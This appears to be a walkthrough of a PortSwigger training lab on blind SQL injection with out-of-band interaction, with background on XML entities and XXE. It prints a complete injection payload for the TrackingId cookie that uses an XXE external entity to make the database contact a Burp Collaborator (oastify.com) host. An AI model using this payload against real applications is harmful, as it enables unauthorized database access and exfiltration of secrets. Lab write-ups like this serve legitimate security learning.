Hello 



today we are going to talking about new technique of blind SQL injection. 

Blind SQL injection with out-of-band interaction is a technique used when the application is not returning the results of the injected SQL query in the application's response. It involves triggering an out-of-band interaction, such as a DNS or HTTP request, to exfiltrate data from the database.

This technique can be used when the application is blind to the injected SQL. In this scenario, the application may not return any errors or data in response to a SQL injection attempt.

Blind SQL injection with out-of-band interaction can be useful in scenarios where traditional SQL injection techniques are not effective, and can be used to retrieve sensitive information, such as usernames, passwords, or other secrets from the database. ok now let's start.




****



in the same type of out of band SQL injection attack. it happens when application use XML to transmit data between application and browser.





- what is XML? 


stands for Extensible Markup language. this is programming language such as html but the core difference between them is XML using for store data and transmit data between application and browser. but html using to display data on browser.



The XML is like the JSON, and with the advent of the JSON, the XML began to disappear.



The HTML consists of predefined tags, which means predefined or reserved tags, and you use them like (dev, strong, head), but the XML you name the tag at your convenience, and it is preferable that its name describes the data inside the tag.


there's something called (entity) Inside it stores a value and you can call it in many different places inside the XML Document, and the Entity is defined in a specific place, which is the DTD.



DTD = Document Type Definition


We said that the Entity is like the variable, but it differs in that it not only stores a value that you just put in, but you can store a value from the Local file, or from an external site, and this is called External Entity, and this causes many attacks.


The problem is with the Entity, and the one that causes the XXE vulnerability is the Attribute called SYSTEM, which in turn tells the Entity that its data will be obtained from a local file or remote source in general, and this is an example of the weak code that you can exploit.




- Definition of XXE vulnerability?



It is a vulnerability that occurs when Entity takes its value or data from a file on the server or from an external site. Therefore, here I can change the file name and display the content of another file or display an external site other than the one in the original code. This will make the server with the XML file on it send a request to an external server, and thus an SSRF attack will occur.



****





Access the lab and send request to repeater. Port swiggers facilitate testing and detect vulnerable parameter it in (TrackingId)  but in real scenario we should test all of parameters that we encounter during testing.




![1](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/822a6623-899b-4a22-b40e-b07fafc67246)



now let's start. 





****



open cheat-cheat in portswigger this has the most of queries in SQL Injection attack https://portswigger.net/web-security/sql-injection/cheat-sheet



then go to DNS Lookup because response of database will send to third party server, and it will not respond in application response 



![3](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/2f7ca3e9-299d-4ac7-bfed-b349f2ecdeec)



****


now open collaborator this is as external server, and we can control it. 




![4](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/19388d1f-2bdb-4ca3-93ae-851141e112fe)





then press copy to get the link.


![4](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/d3a09f21-95aa-43f2-a9ca-08e776be7436)
 



save the link in note .




****






now we need to create the query to sending to database and response will return to burp collaborator. 


query will be as following:

TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//nf6cm0ce59rcbmazznh3uosmyd46s1gq.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--



- explain: first break query with ' then use union select to collect and merge the results from the SELECT query with another query that is obtained. The EXTRACTVALUE function is used to extract the values contained within the XML. By using the XXE vulnerability found in the Doctype, a file is called from an external website by inserting it as an 'entity' within the XML used. In this example, a file from the website "http://burp-collaborator-subdomain/" is inserted, and the value of the retrieved file is stored inside the <l>...</l> expression within the code.




note don't forget to add collaborator link in this query . 


****





now send the request 


![6](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/3ebf4cb3-aa20-4134-80da-236587829b71)




response will send to collaborator as following:



![7](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/b8235016-e12d-4b84-8f1e-dc1e093239e6)





this mean content of database will display in collaborator. in a real-world situation, you would use Burp Collaborator to verify that your payload had indeed triggered a DNS lookup and potentially exploit this behavior to exfiltrate sensitive data from the application. 







![5](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/4df54d5e-13da-4f1d-838a-098c9c03a7f1)





now we solve the lab thank you 🥇 